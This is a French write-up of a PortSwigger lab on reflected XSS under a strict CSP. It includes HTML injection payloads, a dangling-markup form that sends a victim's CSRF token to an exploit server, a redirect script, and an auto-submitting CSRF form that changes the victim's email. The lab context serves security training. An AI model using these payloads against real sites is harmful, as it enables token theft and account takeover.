---
icon: code
---

# XSS réfléchi protégé par une CSP très stricte — attaque par balisage suspendu

### Reflected XSS protected by very strict CSP, with dangling markup attack

{% embed url="https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack" %}

#### Objectif du labo

* Réaliser une attaque XSS qui contourne la CSP et exfiltre le jeton CSRF d’un utilisateur simulé (via Burp Collaborator).
* Utiliser ensuite ce jeton pour changer l’adresse e-mail de la victime en `hacker@evil-user.net`.
* Le vecteur visible pour la victime doit contenir le mot **Click** (par ex. `Click me`) pour l’inciter à cliquer.
* Compte de test : `wiener:peter`.

#### Observations initiales

* Dans le formulaire de mise à jour de l’e-mail, en ajoutant `?email=` dans l’URL on contrôle la valeur (`value`) de l’input `email`.

<figure><img src="../../.gitbook/assets/image (389).png" alt=""><figcaption></figcaption></figure>

Le champ est vulnérable à une injection de balises HTML (exemples d’essais) :

* `test"><h1>test</h1>` → le `<h1>` est injecté et rendu.

```html
test"><h1>test</h1>
```

<figure><img src="../../.gitbook/assets/image (390).png" alt="" width="422"><figcaption></figcaption></figure>

* `test"><script>alert(0)</script>` → le `<script>` apparaît dans le formulaire mais **n’est pas exécuté**.

```javascript
test"><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (391).png" alt="" width="429"><figcaption></figcaption></figure>

La console navigateur indique un blocage lié à la politique de sécurité :

{% hint style="danger" %}
Content-Security-Policy: The page’s settings blocked an inline script (script-src-elem) from being executed because it violates the following directive: “script-src 'self'”
{% endhint %}

<figure><img src="../../.gitbook/assets/image (392).png" alt=""><figcaption></figcaption></figure>

En-tête CSP observé :

`content-security-policy`\
`default-src 'self';object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';`

<figure><img src="../../.gitbook/assets/image (393).png" alt=""><figcaption></figcaption></figure>

#### Stratégie d’attaque (dangling markup)

* Plutôt que d’injecter un `<script>` (bloqué par la CSP), on ferme le formulaire courant et on **crée un nouveau formulaire** dont l’attribut `action` pointe vers notre serveur d’exploit (exploit server). Ce formulaire contient un bouton intitulé « Click me » pour inciter l’utilisateur à cliquer.

Exemple d’injection qui ferme le formulaire et en crée un nouveau (format URL-encodé dans la redirection) :

{% code overflow="wrap" %}
```javascript
test"></form><form class="login-form" name"change-email-form" action="https://exploit-0a0b002e04ca637f81f4ed8a01da00c2.exploit-server.net/exploit" method="GET"><button class="button" type="submit">Click me</button
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (394).png" alt=""><figcaption></figcaption></figure>

* En ouvrant ce lien depuis la machine de la victime (par exemple via une redirection), si la victime clique sur le bouton, le CSRF token est envoyé dans l’URL vers le serveur d’exploit et apparaît dans les logs du serveur adverse.

<figure><img src="../../.gitbook/assets/image (395).png" alt=""><figcaption></figcaption></figure>

#### Exemple de redirection injectée (pour forcer l’utilisateur vers la page vulnérable avec la charge utile)

* Script injecté côté attaquant pour rediriger la victime vers la page contenant la charge utile (URL encodée) :

```javascript
<script>
location="https://0a4100a704a163818169ee1c00f10037.web-security-academy.net/my-account?email=test%22%3E%3C/form%3E%3Cform%20class=%22login-form%22%20name%22change-email-form%22%20action=%22https://exploit-0a0b002e04ca637f81f4ed8a01da00c2.exploit-server.net/exploit%22%20method=%22GET%22%3E%3Cbutton%20class=%22button%22%20type=%22submit%22%3EClick%20me%3C/button"
</script>
```

* Une fois la victime redirigée et le bouton cliqué, le token CSRF se retrouve dans les logs du serveur d’exploit.

<figure><img src="../../.gitbook/assets/image (396).png" alt=""><figcaption></figcaption></figure>

#### Exploitation post-exfiltration : utilisation du CSRF token pour changer l’e-mail

* Après avoir obtenu le token CSRF (depuis les logs du serveur d’exploit), on construit une page HTML qui soumet un POST vers `/my-account/change-email` avec:
  * `email = hacker@evil-user.net`
  * `csrf = <token_obtenu>`

<figure><img src="../../.gitbook/assets/image (397).png" alt="" width="563"><figcaption></figcaption></figure>

Exemple de PoC HTML généré (par Burp ou manuellement) pour effectuer la requête POST automatisée

<figure><img src="../../.gitbook/assets/image (398).png" alt=""><figcaption></figcaption></figure>

```html
<html>
  <body>
    <form action="https://0a4100a704a163818169ee1c00f10037.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacker@evil-user.net" />
      <input type="hidden" name="csrf" value="L0joiDIMrKKrO7jkqiC6sLYR5MNEbUfu" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```
